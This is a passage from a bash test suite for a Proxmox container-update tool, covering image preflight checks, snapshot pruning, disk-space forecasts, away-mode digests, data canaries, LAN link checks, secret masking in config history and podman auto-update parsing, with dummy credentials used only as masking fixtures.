KC='{"services":{"app":{"image":"ghcr.io/x/dash:latest","healthcheck":{"test":["CMD","curl","-f","http://localhost:3000/health"]},"ports":[{"target":3000,"published":"3000","protocol":"tcp"}]},"side":{"image":"redis:7"},"built":{"build":{"context":"."}}}}'
OLDC='{"Env":["PATH=/usr/local/bin:/usr/bin:/bin"],"ExposedPorts":{"3000/tcp":{}},"Entrypoint":["/dash"]}'
NEWC='{"Env":["PATH=/usr/local/bin:/usr/bin:/bin"],"ExposedPorts":{"3000/tcp":{}},"Entrypoint":["/dash"]}'
pf_setup "$KC" "$OLDC" "$NEWC" "$(printf '%s\n' 'Y sha256:aaaa1111aaaa /usr/bin/curl' 'Y sha256:aaaa1111aaaa /bin/sh' 'N sha256:bbbb2222bbbb /usr/local/bin/curl' 'N sha256:bbbb2222bbbb /usr/bin/curl' 'N sha256:bbbb2222bbbb /bin/curl' 'N sha256:bbbb2222bbbb /bin/sh' '@@os sha256:aaaa1111aaaa' 'ID=alpine' 'VERSION_ID=3.20.1' '@@os sha256:bbbb2222bbbb')"
eq "preflight refs: services with a container and an image" "app ghcr.io/x/dash:latest sha256:aaaa1111aaaa|side redis:7 sha256:cccc" "$($IC refs "$PW" | paste -sd'|')"
eq "preflight plan: healthcheck program looked up along PATH in both images + shell + os" \
   "sha256:aaaa1111aaaa /bin/curl|sha256:aaaa1111aaaa /bin/sh|sha256:aaaa1111aaaa /usr/bin/curl|sha256:aaaa1111aaaa /usr/local/bin/curl|sha256:aaaa1111aaaa @os|sha256:bbbb2222bbbb /bin/curl|sha256:bbbb2222bbbb /bin/sh|sha256:bbbb2222bbbb /usr/bin/curl|sha256:bbbb2222bbbb /usr/local/bin/curl|sha256:bbbb2222bbbb @os" \
   "$($IC plan "$PW" | paste -sd'|')"
V=$($IC verdict "$PW")
eq "preflight: the dashboard case -> hold (curl gone)" "HOLD app app@bbbb2222bbbb its healthcheck runs curl, which the new image no longer has" "$(grep ^HOLD <<<"$V")"
eq "preflight: ...and reports distroless + no shell" "INFO app base system alpine 3.20.1 -> unknown (no os-release, e.g. distroless)|INFO app the new image has no shell (/bin/sh)" "$(grep ^INFO <<<"$V" | paste -sd'|')"
eq "preflight: acknowledged -> no hold" "0|1" "$($IC verdict "$PW" "x@1 app@bbbb2222bbbb" | grep -c ^HOLD)|$($IC verdict "$PW" "app@bbbb2222bbbb" | grep -c 'accepted')"
pf_setup "$KC" "$OLDC" "$NEWC" "$(printf '%s\n' 'N sha256:aaaa1111aaaa /usr/bin/curl' 'N sha256:bbbb2222bbbb /usr/bin/curl')"
eq "preflight: program missing in both -> info only (was failing before)" "0|1" "$($IC verdict "$PW" | grep -c ^HOLD)|$($IC verdict "$PW" | grep -c 'neither image')"
pf_setup "$KC" "$OLDC" "$NEWC" "$(printf '%s\n' 'Y sha256:aaaa1111aaaa /usr/bin/curl' 'Y sha256:bbbb2222bbbb /usr/local/bin/curl')"
eq "preflight: program moved within PATH -> fine" "" "$($IC verdict "$PW" | grep ^HOLD)"
VC='{"services":{"app":{"image":"x/app:1","volumes":[{"type":"bind","source":"/srv/app","target":"/data"}],"ports":[{"target":8080,"protocol":"tcp"}]}}}'
pf_setup "$VC" '{"User":"","Volumes":{"/data":{}},"ExposedPorts":{"8080/tcp":{}}}' '{"User":"1000:1000","Volumes":{"/config":{}},"ExposedPorts":{"9000/tcp":{}}}' ""
V=$($IC verdict "$PW")
eq "preflight: user change with a bind mount -> hold" "1" "$(grep -c '^HOLD app .* runs as 1000:1000 instead of root: files in its volumes' <<<"$V")"
eq "preflight: mounted path no longer the image's volume -> hold" "1" "$(grep -c '^HOLD app .* it mounts /data, but the new image keeps its data in /config' <<<"$V")"
eq "preflight: published port no longer exposed -> hold" "1" "$(grep -c '^HOLD app .* it publishes 8080/tcp, but the new image exposes 9000/tcp instead' <<<"$V")"
pf_setup '{"services":{"app":{"image":"x/app:1","user":"1000"}}}' '{"User":""}' '{"User":"node"}' ""
eq "preflight: compose sets the user -> image user change irrelevant" "" "$($IC verdict "$PW")"
pf_setup '{"services":{"app":{"image":"x/app:1"}}}' '{"User":""}' '{"User":"node"}' ""
eq "preflight: user change without volumes -> info" "INFO app the new image runs as node instead of root" "$($IC verdict "$PW")"
pf_setup '{"services":{"app":{"image":"x/app:1"}}}' '{"Healthcheck":{"Test":["CMD-SHELL","wget -qO- localhost || exit 1"]}}' '{"Healthcheck":{"Test":["CMD-SHELL","wget -qO- localhost || exit 1"]}}' "$(printf '%s\n' 'Y sha256:aaaa1111aaaa /bin/sh' 'Y sha256:aaaa1111aaaa /usr/bin/wget' 'Y sha256:bbbb2222bbbb /bin/sh' 'N sha256:bbbb2222bbbb /usr/bin/wget')"
eq "preflight: image's own CMD-SHELL healthcheck: shell kept, wget gone -> hold" "HOLD app app@bbbb2222bbbb its healthcheck runs wget, which the new image no longer has" "$($IC verdict "$PW" | grep ^HOLD)"
pf_setup '{"services":{"app":{"image":"x/app:1","healthcheck":{"disable":true}}}}' '{"Healthcheck":{"Test":["CMD","curl"]}}' '{"Healthcheck":{"Test":["CMD","curl"]}}' 'Y sha256:aaaa1111aaaa /usr/bin/curl'
eq "preflight: healthcheck disabled in compose -> nothing" "" "$($IC verdict "$PW")"
printf '@@new app sha256:aaaa1111aaaa\n{}\n@@old app sha256:aaaa1111aaaa\n{}\n' >"$PW/images"
eq "preflight: image unchanged -> nothing to check" "|" "$($IC plan "$PW")|$($IC verdict "$PW")"
printf 'not json' >"$PW/config.json"
eq "preflight: unreadable compose config -> no refs, no crash" "0" "$($IC refs "$PW" | grep -c .)"
rm -rf "$PW"

echo "== restore_prune: retention after a rolled-back or failed run, too"
rpr() { ( snap_prune() { echo "snap $1 $2"; }; vzdump_prune() { echo "vzdump $1 $2"; }; KEEP_SNAPSHOTS=$1; restore_prune 104 "$2" ) }
eq "snapshot: prune to KEEP_SNAPSHOTS" "snap 104 5" "$(rpr 5 patchpilot-20261212-0330)"
eq "vzdump backup: prune backups" "vzdump 104 3" "$(rpr 3 local:backup/vzdump-lxc-104-2026_12_12-03_30_00.tar.zst)"
eq "KEEP_SNAPSHOTS=0: this run's restore point still stays" "snap 104 1" "$(rpr 0 patchpilot-20261212-0330)"

echo "== snapshot budget: only dated update snapshots, never failed-state or pre-release ones"
SB=$( thin_pools() { echo pve/data; }; g_label() { echo CT; }; log() { :; }
      lvm_quiet() { echo "$4"; }; gib() { echo "$1"; }
      snap_costs() { printf '102\t%s\t100\t0\t-\n' patchpilot-failed-20261101-0300 patchpilot-pre-trixie-20261101 \
                     patchpilot-20261130-0300 patchpilot-20261201-0300; }
      DRY_RUN=0 SNAP_PREFIX=patchpilot SNAP_BUDGET_BYTES=50; snap_budget_prune | sort -u | paste -sd' ' )
eq "snap_budget_prune: drops the older dated snapshot only" "patchpilot-20261130-0300" "$SB"
SB=$( thin_pools() { echo pve/data; }; g_label() { echo CT; }; log() { :; }; lvm_quiet() { echo "$4"; }; gib() { echo "$1"; }
      snap_costs() { printf '102\t%s\t100\t0\t-\n' patchpilot-failed-20261101-0300 patchpilot-pre-trixie-20261101 patchpilot-20261201-0300; }
      DRY_RUN=0 SNAP_PREFIX=patchpilot SNAP_BUDGET_BYTES=50; snap_budget_prune | sort -u | paste -sd' ' )
eq "snap_budget_prune: failed-state, pre-release and the only dated snapshot are kept" "" "$SB"
echo "== space: snapshot costs + pool forecast (space.py)"
SP="python3 -I $LIB/space.py"; SW=$(mktemp -d)
printf '%s\n' 'vm-102-disk-0|10|2026-11-01 10:00:00 +0100' \
  'snap_vm-102-disk-0_autoupd-20261130-0334|11|2026-11-30 03:34:00 +0100' 'snap_vm-102-disk-0_autoupd-20261201-0344|12|2026-12-01 03:44:00 +0100' \
  'snap_vm-100-disk-0_pre-trixie|20|2026-11-28 17:00:00 +0100' 'snap_vm-100-disk-1_pre-trixie|21|2026-11-28 17:00:01 +0100' \
  'vm-200-state-before|30|2026-11-29 12:00:00 +0100' 'snap_vm-200-disk-0_before|31|2026-11-29 12:00:00 +0100' \
  'snap_vm-999-disk-0_gone|99|2026-11-29 12:00:00 +0100' 'pp-root-snap||2026-11-29 12:00:00 +0100' >"$SW/lvs"
printf '%s\n' '10 500000000000 400000000000' '11 300000000000 41000000000' '12 300000000000 2000000000' \
  '20 8000000000 1000000000' '21 1000000000 500000000' '30 4000000000 4000000000' '31 9000000000 100000000' >"$SW/thinls"
eq "space: per guest snapshot, disks + VM RAM state summed, most expensive first" \
   "102 autoupd-20261130-0334 41000000000 2026-11-30|200 before 4100000000 2026-11-29|102 autoupd-20261201-0344 2000000000 2026-12-01|100 pre-trixie 1500000000 2026-11-28" \
   "$($SP snaps "$SW/lvs" "$SW/thinls" | awk -F'\t' '{print $1, $2, $3, $5}' | paste -sd'|')"
eq "space: origin volumes and LVs without thin_ls data are left out" "0" "$($SP snaps "$SW/lvs" "$SW/thinls" | grep -cE '^(999|102	vm-)')"
T0=1796100000
: >"$SW/hist"; for i in 0 1 2 3 4 5 6 7 8 9; do printf '%s\tpve/data\t%s\t3.0\n' $((T0 + i * 86400)) "$(awk -v i=$i 'BEGIN{printf "%.2f", 60 + i * 0.5}')" >>"$SW/hist"; done
printf '%s\tother/pool\t10\t1\n' $((T0 + 9 * 86400)) >>"$SW/hist"
eq "forecast: +0.5%/day from 64.5% -> 80% in 31 days, 90% in 51" "0.50|64.5|31|51" "$($SP forecast "$SW/hist" pve/data $((T0 + 9 * 86400)) 80 90 | tr '\t' '|')"
eq "forecast: too little history -> nothing" "" "$($SP forecast "$SW/hist" pve/data $((T0 + 3 * 86400)) 80 90)"
eq "forecast: other pool, 1 point -> nothing" "" "$($SP forecast "$SW/hist" other/pool $((T0 + 9 * 86400)) 80 90)"
: >"$SW/hist"; for i in 0 1 2 3 4 5 6 7; do printf '%s\tpve/data\t%s\t3.0\n' $((T0 + i * 86400)) "$(awk -v i=$i 'BEGIN{printf "%.1f", 67 - (i % 2) * 0.4}')" >>"$SW/hist"; done
eq "forecast: flat/noisy -> not rising" "-|-" "$($SP forecast "$SW/hist" pve/data $((T0 + 7 * 86400)) 80 90 | cut -f3,4 | tr '\t' '|')"
: >"$SW/hist"; for i in 0 1 2 3 4 5; do printf '%s\tpve/data\t%s\t3.0\n' $((T0 + i * 86400)) $((85 + i)) >>"$SW/hist"; done
eq "forecast: already past the warning level -> 0 days to warn" "0|0" "$($SP forecast "$SW/hist" pve/data $((T0 + 5 * 86400)) 80 90 | cut -f3,4 | tr '\t' '|')"
printf '%s\tpve/data\t50\t3\n' $((T0 - 40 * 86400)) >>"$SW/hist"
eq "forecast: points older than 30 days are ignored" "1.00" "$($SP forecast "$SW/hist" pve/data $((T0 + 5 * 86400)) 80 90 | cut -f1)"
eq "thin_dm: dm escaping of VG/LV names" "my--vg-thin--pool" "$(thin_dm my-vg/thin-pool)"
rm -rf "$SW"

echo "== away mode"
AWD=$(mktemp -d); OLD_STATE=$PP_STATE_DIR; PP_STATE_DIR=$AWD; AWAY_FILE=$AWD/away; AWAY_LOG=$AWD/away-log.tsv
printf 'FROM=2026-12-20\nTO=2027-01-04\n' >"$AWAY_FILE"
eq "away: before FROM -> not active"   1 "$(away_active 2026-12-19; echo $?)"
eq "away: on FROM -> active"           0 "$(away_active 2026-12-20; echo $?)"
eq "away: day before TO -> active"     0 "$(away_active 2027-01-03; echo $?)"
eq "away: on TO (back) -> not active"  1 "$(away_active 2027-01-04; echo $?)"
printf 'FROM=yesterday\nTO=x\n' >"$AWAY_FILE"
eq "away: garbage in the state file -> not active" 1 "$(away_active 2026-12-25; echo $?)"
rm -f "$AWAY_FILE"
eq "away: start date after return date -> refused" "2" "$(cmd_away 2027-01-04..2026-12-20 >/dev/null 2>&1; echo $?)"
eq "away: return date in the past -> refused" "2" "$(cmd_away 2020-01-01..2020-01-04 >/dev/null 2>&1; echo $?)"
eq "away: not a date -> refused" "2" "$(cmd_away soon..later >/dev/null 2>&1; echo $?)"
eq "away until DATE -> from today" "FROM=$(date +%F)|TO=$(date -d '+10 days' +%F)" "$(cmd_away until "$(date -d '+10 days' +%F)" >/dev/null; paste -sd'|' "$AWAY_FILE")"
eq "away status: on" "away mode: ON until $(date -d '+10 days' +%F) (since $(date +%F))" "$(cmd_away status | head -n 1)"
T=$(date -d 2026-12-22 +%s)
printf '%s\tresult\t-\t%s\n' "$T" 'ct=102 name=beta status=updated pkgs=3 sec=3 apps=""' $((T + 86400)) 'ct=102 name=beta status=updated pkgs=2 sec=2' \
    $((T + 86400)) 'ct=103 name=dns status=rolled-back reason="health: FTL down" pkgs=4 sec=4' $((T + 86400)) 'ct=105 name=delta status=ok pkgs=0 sec=0' >"$AWAY_LOG"
printf '%s\tdeferred\tCT102-apps\t%s\n' "$T" 'CT102 beta: IMMICH_VERSION v3.4.2 -> v3.5.0 (would bump .env); ' $((T + 86400)) 'CT102 beta: IMMICH_VERSION v3.4.2 -> v3.5.1 (would bump .env); ' >>"$AWAY_LOG"
printf '%s\tdeferred\tCT110-os\t%s\n' "$T" 'CT110 alpine1: package updates (apk has no security-only mode)' >>"$AWAY_LOG"
printf '%s\tnotice\t-\t%s\n' "$T" 'CT104 old: 2 security update(s) waiting' $((T + 86400)) 'CT104 old: 2 security update(s) waiting' >>"$AWAY_LOG"
printf '%s\thost\t-\thost run skipped\n' "$T" $((T + 7 * 86400)) >>"$AWAY_LOG"
DG=$(python3 -I "$LIB/away.py" digest "$AWAY_LOG" 2026-12-20 2027-01-04)
eq "digest: installed per guest, summed" "- CT102 beta: 5 package(s) in 2 run(s)" "$(grep '^- CT102 beta: 5' <<<"$DG")"
eq "digest: problems with date and reason" "- CT103 dns: rolled-back on 2026-12-23: health: FTL down" "$(grep 'rolled-back' <<<"$DG")"
eq "digest: deferred = latest per guest" "- CT102 beta: IMMICH_VERSION v3.4.2 -> v3.5.1 (would bump .env)" "$(grep 'IMMICH_VERSION' <<<"$DG")"
eq "digest: apk guest waits" "1" "$(grep -c 'CT110 alpine1: package updates' <<<"$DG")"
eq "digest: host paused, counted" "1" "$(grep -c 'host updates (paused for 2 weekly run' <<<"$DG")"
eq "digest: repeated notice once" "1" "$(grep -c 'CT104 old' <<<"$DG")"
eq "digest: empty log -> nothing waiting" "No security updates were needed.|Nothing is waiting." "$(python3 -I "$LIB/away.py" digest /nonexistent 2026-12-20 2027-01-04 | grep -E '^(No|Nothing)' | paste -sd'|')"
eq "away: new period refused while one with history exists" "2" "$(cmd_away until "$(date -d '+20 days' +%F)" >/dev/null 2>&1; echo $?)"
OUT=$(cmd_away off)
eq "away off: digest printed, period archived" "1|0|1" "$(grep -c 'While you were away' <<<"$OUT")|$(ls "$AWD"/away "$AWD"/away-log.tsv 2>/dev/null | wc -l)|$(ls "$AWD"/away-archive/ | wc -l)"
# away_guest: apt -> security; apk -> wait; apps planned not applied
ag() { ( GL=CT; OS_UPDATE=1; APPS=("compose:/srv/x"); APP_LOG=""; DRY_RUN=0
         app_step() { APP_LOG+="compose $3: would pull+up; "; }; log() { :; }
         away_guest 9 n "$1"; echo "$OS_UPDATE ${#APPS[@]} ${APPS_DEFER:-0}" ); }
eq "away_guest: apt -> security-only, apps deferred but kept for the health check" "security 1 1" "$(ag apt-get)"
eq "away_guest: apk -> no OS updates" "0 1 1" "$(ag apk)"
eq "away_guest: what waits is recorded (apt: apps; apk: os + apps)" "3" "$(grep -c deferred "$AWAY_LOG")"
PP_STATE_DIR=$OLD_STATE; rm -rf "$AWD"

echo "== data canaries"
CL=$(CANARY_MAX_DROP_PCT=5; CANARIES=("immich:/opt/app" "photos|files:/srv/photos|0" "preset:pihole" "rows|cmd:echo 12"); canary_list)
eq "canary_list: auto name, explicit name + tolerance, preset, default tolerance" \
   "immich-opt-app|immich:/opt/app|5 photos|files:/srv/photos|0 pihole-lists|0 pihole-domains|50 rows|cmd:echo 12|5" \
   "$(awk -F'\t' '{print ($1 ~ /^pihole/) ? $1"|"$3 : $1"|"$2"|"$3}' <<<"$CL" | paste -sd' ')"
eq "canary_list: jellyfin preset keeps its shell parameter expansions" 'd=${f%%:*}; t=${f#*:}' "$(CANARY_MAX_DROP_PCT=5; CANARIES=(preset:jellyfin); canary_list | grep -o 'd=${f%%:\*}; t=${f#\*:}')"
CL=$(CANARY_MAX_DROP_PCT=5; CANARIES=("cmd:find /data -type f | wc -l" "n|cmd:ls /x | wc -l|25" "cmd:a | b|7"); canary_list)
eq "canary_list: shell pipes in a cmd: spec stay in the spec (with and without NAME / MAX)" \
   "cmd-find--data--type-f---wc--l|cmd:find /data -type f | wc -l|5 n|cmd:ls /x | wc -l|25 cmd-a---b|cmd:a | b|7" \
   "$(awk -F'\t' '{print $1"|"$2"|"$3}' <<<"$CL" | paste -sd' ')"
CW=$(mktemp -d)
printf 'a\t1000\nb\t200\nc\tERR no db\nd\t50\ne\t10\n' >"$CW/before"
printf 'a\t990\nb\t150\nc\t5\nd\tERR timeout\ne\t0\n' >"$CW/after"
CMP=$(printf 'a\tx\t5\nb\tx\t5\nc\tx\t5\nd\tx\t5\ne\tx\t50\n' | canary_compare "$CW/before" "$CW/after")
eq "canary_compare: within tolerance -> fine" "0" "$(grep -c 'check a ' <<<"$CMP")"
eq "canary_compare: dropped too far" "data check b dropped 200 -> 150 (-25.0%, at most 5% allowed)" "$(grep 'check b ' <<<"$CMP")"
eq "canary_compare: not measurable before -> ignored" "0" "$(grep -c 'check c ' <<<"$CMP")"
eq "canary_compare: measurable before, not after -> problem" "data check d could not be measured (was 50): timeout" "$(grep 'check d ' <<<"$CMP")"
eq "canary_compare: to zero always fails, even with a big tolerance" "1" "$(grep -c 'check e dropped 10 -> 0' <<<"$CMP")"
printf 'a\t1000\n' >"$CW/before"; printf 'a\t5000\n' >"$CW/after"
eq "canary_compare: growth is fine" "" "$(printf 'a\tx\t0\n' | canary_compare "$CW/before" "$CW/after")"
rm -rf "$CW"
eq "canary_measure: last number of the output counts" "42" "$(gsh() { printf 'rows\n----\n 42\n(1 row)\n' | head -n 3; }; canary_measure 1 'cmd:x')"
eq "canary_measure: no number -> error" "1" "$(gsh() { echo nothing; }; canary_measure 1 'cmd:x' >/dev/null; echo $?)"

echo "== broken links (links.py)"
LP="python3 -I $LIB/links.py"
LX=$(printf '%s\n' \
  '/a/compose.yml:12:      DASHBOARD_URL: "http://192.168.20.130:2283"' \
  '/a/.env:3:DB_URL=postgres://app:s3cretPW@192.168.10.4/app' \
  '/a/.env:4:# OLD_URL=http://192.168.10.99:80' \
  '/a/.env:5:REDIS=redis://app_redis:6379' \
  '/a/.env:6:INTERNAL=http://172.18.0.5:3000' \
  '/a/.env:7:PUBLIC=https://example.com/x https://github.com' \
  '/a/.env:8:DNS=192.168.10.2' \
  '/a/.env:9:  - "UPSTREAM=http://dns/admin"' \
  '/a/.env:10:NAS=http://srv.lan:5000 and http://127.0.0.1:8080' \
  '/a/app.json:2:  "version": "1.2.3.4", "dns": "10.0.0.53:53"' | $LP extract 172.18.0.0/16 dns,app)
eq "links extract: LAN URLs, bare IPs, guest names, .lan names; key names kept" \
   "12|DASHBOARD_URL|http|192.168.20.130|2283 3|DB_URL|postgres|192.168.10.4|5432 8|DNS|-|192.168.10.2|- 9|UPSTREAM|http|dns|80 10|NAS|http|srv.lan|5000 2|version|-|10.0.0.53|53" \
   "$(awk -F'\t' '{print $2"|"$3"|"$4"|"$5"|"$6}' <<<"$LX" | paste -sd' ')"
eq "links extract: password in a URL never comes out" "0" "$(grep -c s3cretPW <<<"$LX")"
eq "links extract: comments, docker networks, public sites, loopback, container names, versions left out" "0" "$(grep -cE '192.168.10.99|172.18|example.com|github|127.0.0.1|app_redis|1.2.3.4' <<<"$LX")"
LW=$(mktemp -d)
printf '%s\n' "$LX" >"$LW/refs"
printf '%s\n' '192.168.20.130 2283 dead' '192.168.10.4 5432 ok' '192.168.10.2 - ok' 'dns 80 ok' 'srv.lan 5000 noname' '10.0.0.53 53 dead' >"$LW/probes"
printf 'CT102\tbeta\t192.168.10.4\t\nCT103\tdns\t192.168.10.2\t\nCT104\told\t192.168.10.20\t10.0.0.53\n' >"$LW/guests"
printf '192.168.10.0/24\n' >"$LW/hostnets"
LC=$($LP classify "$LW/refs" "$LW/probes" "$LW/guests" "$LW/hostnets")
eq "links classify: renumbered network" "dead|not on any network this host is on (192.168.10.0/24): renumbered network?" "$(awk -F'\t' '$4 ~ /192.168.20.130/ {print $5"|"$6}' <<<"$LC")"
eq "links classify: ok links name their guest" "-> CT102 beta|-> CT103 dns|-> CT103 dns" "$(awk -F'\t' '$5=="ok" {print $6}' <<<"$LC" | paste -sd'|')"
eq "links classify: unresolvable name" "noname|the name does not resolve in this guest" "$(awk -F'\t' '$4 ~ /srv.lan/ {print $5"|"$6}' <<<"$LC")"
eq "links classify: old address of a guest that moved" "old address of CT104 old (now 192.168.10.20)" "$(awk -F'\t' '$4 ~ /10.0.0.53/ {print $6}' <<<"$LC")"
printf '%s\n' '192.168.10.4 5432 dead' >"$LW/probes"
eq "links classify: a guest that doesn't answer on that port" "CT102 beta does not answer on port 5432" "$($LP classify "$LW/refs" "$LW/probes" "$LW/guests" "$LW/hostnets" | awk -F'\t' '$4 ~ /10.4:5432/ {print $6}')"
eq "links classify: target shown without user:password" "postgres://192.168.10.4:5432" "$(awk -F'\t' '$4 ~ /postgres/ {print $4}' <<<"$LC")"
rm -rf "$LW"
eq "link_ignored: file glob" "0" "$(LINK_IGNORE="/home/*/backup*.yml"; link_ignored /home/user/backupcompose.yml http://1.2.3.4:5; echo $?)"
eq "link_ignored: host:port and host" "0 0 1" "$(LINK_IGNORE="10.0.0.9:80 srv.lan"; link_ignored /x http://10.0.0.9:80; echo -n "$? "; link_ignored /x https://srv.lan:5001; echo -n "$? "; link_ignored /x http://10.0.0.9:81; echo $?)"

echo "== config history masking (history.py)"
HD=$(mktemp -d); mkdir -p "$HD/g/etc" "$HD/g/app"
cat >"$HD/g/app/.env" <<'ENVX'
DB_PASSWORD=hunter2secret
DB_USERNAME=postgres
IMMICH_VERSION=v3.4.2
export API_KEY="abcd1234efgh"
REDIS_URL=redis://default:redispass99@cache:6379/0
EMPTY_PASSWORD=
PASSWORD_FILE=${SECRET_FILE}
ENVX
cat >"$HD/g/app/config.json" <<'JSONX'
{ "auth": { "clientSecret": "s3cr3t-json", "enabled": true },
  "url": "https://user:pw@example.org/x", "port": 8080 }
JSONX
printf '[Interface]\nPrivateKey = wgprivkey0123456789=\nAddress = 10.8.0.2/24\n' >"$HD/g/etc/wg0.conf"
printf 'cert\n-----BEGIN OPENSSH PRIVATE KEY-----\nAAAAB3NzaC1yc2EAAAADAQABAAABAQ\nmore\n-----END OPENSSH PRIVATE KEY-----\nafter\n' >"$HD/g/etc/key.txt"
printf 'bin\0ary' >"$HD/g/etc/blob"
python3 -I "$LIB/history.py" mask "$HD/g" "$HD/k"
ALL=$(cat "$HD/g/app/.env" "$HD/g/app/config.json" "$HD/g/etc/wg0.conf" "$HD/g/etc/key.txt")
eq "history mask: no secret survives" "0" "$(grep -cE 'hunter2secret|abcd1234efgh|redispass99|s3cr3t-json|wgprivkey|AAAAB3Nza|:pw@' <<<"$ALL")"
eq "history mask: ordinary values stay readable" "3" "$(grep -cE '^DB_USERNAME=postgres$|^IMMICH_VERSION=v3.4.2$|^Address = 10.8.0.2/24$' <<<"$ALL")"
eq "history mask: masked as <masked:hmac8>" "1" "$(grep -cE '^DB_PASSWORD=<masked:[0-9a-f]{8}>$' "$HD/g/app/.env")"
eq "history mask: URL keeps user and host, not the password" "1" "$(grep -cE '^REDIS_URL=redis://default:<masked:[0-9a-f]{8}>@cache:6379/0$' "$HD/g/app/.env")"
eq "history mask: empty values and \${VAR} references left alone" "EMPTY_PASSWORD=|PASSWORD_FILE=\${SECRET_FILE}" "$(grep -E '^(EMPTY_PASSWORD|PASSWORD_FILE)=' "$HD/g/app/.env" | paste -sd'|')"
eq "history mask: JSON keys too, booleans kept" "1|1" "$(grep -cE '"clientSecret": <masked:' "$HD/g/app/config.json")|$(grep -c '"enabled": true' "$HD/g/app/config.json")"
eq "history mask: private key block -> one line" "cert|<masked private key>|after" "$(paste -sd'|' "$HD/g/etc/key.txt")"
eq "history mask: binary files removed" "0" "$(ls "$HD/g/etc/blob" 2>/dev/null | wc -l)"
eq "history mask: *_KEY / -key names masked, KEY_ID / *_key_file kept" \
   "MEILI_MASTER_KEY=<masked|\"signing-key\": <masked|KEY_ID=5|ssl_key_file=/etc/x" \
   "$(printf 'MEILI_MASTER_KEY=abc123\n"signing-key": "abc"\nKEY_ID=5\nssl_key_file=/etc/x\n' >"$HD/g/k.conf"
      python3 -I "$LIB/history.py" mask "$HD/g" "$HD/k"; sed 's/<masked:.*/<masked/' "$HD/g/k.conf" | paste -sd'|')"
eq "history mask: key file created 0600" "600" "$(stat -c %a "$HD/k")"
m1=$(grep '^DB_PASSWORD' "$HD/g/app/.env"); printf 'DB_PASSWORD=hunter2secret\n' >"$HD/g/app/.env"; python3 -I "$LIB/history.py" mask "$HD/g" "$HD/k"
eq "history mask: same secret, same key -> same tag (changes show, values don't)" "$m1" "$(cat "$HD/g/app/.env")"
printf 'DB_PASSWORD=hunter3secret\n' >"$HD/g/app/.env"; python3 -I "$LIB/history.py" mask "$HD/g" "$HD/k"
eq "history mask: changed secret -> different tag" "1" "$([ "$m1" != "$(cat "$HD/g/app/.env")" ] && echo 1)"
rm -rf "$HD"

echo "== config history: packing the files in the guest, with and without tar"
PK=$(mktemp -d); mkdir -p "$PK/etc/a b" "$PK/only-py" "$PK/none"; echo one >"$PK/etc/a b/x.conf"; echo zwei >"$PK/etc/größe.conf"; echo no >"$PK/etc/not-listed"
printf '%s\n' "$PK/etc/a b/x.conf" "$PK/etc/größe.conf" >"$PK/list"; ln -s "$(readlink -f "$(command -v python3)")" "$PK/only-py/python3"
pk() { ( cd /; env PATH="$1" /bin/sh -c "$HISTORY_PACK_SH"'pack "$1"' _ "$2" >"$PK/out" 2>"$PK/err"; r=$?   # PATH LIST -> rc|files|contents
         rm -rf "$PK/x"; mkdir "$PK/x"; [ -s "$PK/out" ] && tar -xzf "$PK/out" -C "$PK/x" 2>/dev/null
         printf '%s|%s|%s' "$r" "$(cd "$PK/x$PK" 2>/dev/null && find etc -type f | LC_ALL=C sort | paste -sd,)" "$(cat "$PK/x$PK/etc/a b/x.conf" "$PK/x$PK/etc/größe.conf" 2>/dev/null | paste -sd,)" ); }
eq "pack: with tar"                             "0|etc/a b/x.conf,etc/größe.conf|one,zwei" "$(pk "$PATH" "$PK/list")"
eq "pack: no tar (AlmaLinux): the same files with python3" "0|etc/a b/x.conf,etc/größe.conf|one,zwei" "$(pk "$PK/only-py" "$PK/list")"
echo "$PK/etc/gone.conf" >>"$PK/list"
eq "pack: no tar, a file vanished: fails, as with tar" "1 1" "$(for d in "$PATH" "$PK/only-py"; do r=$(pk "$d" "$PK/list"); [ "${r%%|*}" != 0 ] && echo 1; done | paste -sd' ')"
eq "pack: neither tar nor python3: fails and says so"  "1|1" "$(r=$(pk "$PK/none" "$PK/list"); echo "${r%%|*}|$(grep -c 'neither tar nor python3' "$PK/err")")"
eq "pack: the script the guest runs uses it"    "1" "$(grep -c '^{ pack "$l"; echo $? >"$l.rc"; } | base64' <<<"$HISTORY_LIST_SH")"
rm -rf "$PK"

echo "== podman-auto (podauto.py)"
PA="python3 -I $LIB/podauto.py"
paj() { printf '[{"Unit":"%s.service","Container":"abc (%s)","ContainerName":"%s","ContainerID":"abc","Image":"docker.io/library/%s:latest","Policy":"registry","Updated":"%s"}]' "$1" "$1" "$1" "$2" "$3"; }
eq "podauto plan: rootful pending + rootless current, timer enabled for alice" \
   "pending	1|podman auto-update: would update web (docker.io/library/nginx:latest)|timer	alice" \
   "$(printf 'root\t0\tdisabled\t%s\t\nalice\t0\tenabled\t%s\t\n' "$(paj web nginx pending)" "$(paj db postgres false)" | $PA plan | paste -sd'|')"
eq "podauto apply: rootless updated, named USER/NAME" "updated	1|podman auto-update: alice/web (docker.io/library/nginx:latest)" \
   "$(printf 'alice\t0\tdisabled\t%s\t\n' "$(paj web nginx true)" | $PA apply | paste -sd'|')"
eq "podauto apply: a unit Podman rolled back -> failed" "failed	1|podman auto-update FAILED for web (docker.io/library/nginx:latest, rolled back)" \
   "$(printf 'root\t125\tdisabled\t%s\tError: restarting unit web.service\n' "$(paj web nginx 'rolled back')" | $PA apply | paste -sd'|')"
eq "podauto apply: podman failed with output but no failed container -> failed with its error" "failed|1" \
   "$(printf 'root\t125\tdisabled\t%s\tError: registry unreachable\n' "$(paj web nginx false)" | $PA apply | head -n 1 | tr '\t' '|')"
PJ='[{"Unit":"web.service","Container":"0123456789ab (web)","ContainerName":"web","ContainerID":"0123456789abcdef","Image":"i:1","Policy":"registry","Updated":"failed"}'
eq "podauto apply: an image that can't be downloaded changed nothing -> not failed, a nopull line" \
   "current	0|podman auto-update: 0 container(s) current; image not downloaded, unchanged: web (i:1)|nopull	root	web (i:1)" \
   "$(printf 'root\t125\tdisabled\t%s]\tError: checking image updates for container 0123456789abcdef: toomanyrequests\n' "$PJ" | $PA apply | paste -sd'|')"
eq "podauto apply: ...and another container that did update -> updated" "updated	1" \
   "$(printf 'root\t125\tdisabled\t%s,{"ContainerName":"b","ContainerID":"bbbbbbbbbbbbbbbb","Unit":"b.service","Image":"i:2","Updated":"true"}]\tError: updating image for container 0123456789abcdef: timeout\n' "$PJ" | $PA apply | head -n 1)"
eq "podauto apply: failed at the restart, or for an unknown reason -> failed" "failed	1 failed	1" \
